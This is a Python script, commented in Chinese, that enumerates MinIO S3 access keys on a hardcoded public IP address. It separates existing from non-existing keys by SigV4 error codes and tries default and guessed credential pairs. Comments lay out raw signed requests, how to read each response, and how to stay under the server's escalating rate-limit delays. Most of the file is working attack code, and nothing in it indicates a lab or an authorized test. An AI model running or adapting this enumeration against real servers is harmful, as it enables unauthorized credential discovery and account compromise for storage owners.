#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MinIO S3 API(:9000) Access Key 存在性枚举 —— 靠 SigV4 签名错误码区分
原理：
  MinIO S3 端口对 SigV4 签名请求按“AK 是否已注册”返回两种错误：
    - InvalidAccessKeyId     -> AK 不存在（可直接枚举/排除）
    - SignatureDoesNotMatch  -> AK 已注册、仅 secret 不匹配（可继续定向 SK 强度验证）
  匿名（不带 Authorization）ListBuckets 则回 403 AccessDenied，无匿名桶列表权限。
适用：目标只暴露 :9000（S3）、没有 :9001（Console）登录 oracle 时，用此法定 AK 存在性。
"""
import boto3
from botocore.config import Config
from botocore.exceptions import ClientError

ENDPOINT = "http://47.113.222.172:9000"   # 目标 S3 端口

def ak_status(ak, sk):
    s3 = boto3.client(
        "s3",
        endpoint_url=ENDPOINT,
        aws_access_key_id=ak,
        aws_secret_access_key=sk,
        region_name="us-east-1",
        config=Config(signature_version="s3v4", retries={"max_attempts": 0}),
    )
    try:
        s3.list_buckets()
        return ("HIT", None)                     # secret 命中，凭据正确
    except ClientError as e:
        code = e.response["Error"]["Code"]
        if code == "InvalidAccessKeyId":
            return ("AK_NOT_EXIST", code)        # AK 未注册
        if code == "SignatureDoesNotMatch":
            return ("AK_EXISTS_SK_WRONG", code)  # AK 存在，SK 错
        return ("OTHER", code)

if __name__ == "__main__":
    # 两态对照
    print("admin/admin123        ->", ak_status("admin", "admin123"))            # 期望 AK_EXISTS_SK_WRONG
    print("minioadmin/minioadmin ->", ak_status("minioadmin", "minioadmin"))     # 期望 AK_NOT_EXIST（对照）

# ---- 原始请求形式（S3 ListBuckets + SigV4）----
# GET / HTTP/1.1
# Host: 47.113.222.172:9000
# Authorization: AWS4-HMAC-SHA256 Credential=admin/20261111/us-east-1/s3/aws4_request, SignedHeaders=host;x-amz-content-sha256;x-amz-date, Signature=<按 admin123 计算>
# x-amz-content-sha256: <空 body 的 sha256>
# x-amz-date: 20261111T000000Z
# 响应判据：
#   403 + Error Code=SignatureDoesNotMatch -> AK 存在、SK 错
#   403 + Error Code=InvalidAccessKeyId    -> AK 不存在
#
# ---- 匿名对照（不带 Authorization）----
# GET / HTTP/1.1
# Host: 47.113.222.172:9000
#   -> 403 AccessDenied（无匿名 ListBuckets 权限，用于确认基线）

# ---- 失败常见原因 ----
# 1) 目标不是 MinIO / 不是 S3 端口：先确认响应头 Server: MinIO、X-Ratelimit-Limit 存在。
# 2) 9000 不可达：前置条件目标 S3 端口可达，先 nc/TCP 连通性探测。
# 3) 高频请求触发 MinIO 惩罚性延时（阶梯上升），建议 >=2s/请求。
# 4) endpoint_url 带路径导致签名 host/路径错误：ListBuckets 固定对根路径 GET / 签名。
# 5) 匿名对照也报错而非 AccessDenied：说明目标可能已配匿名读，需重新评估基线。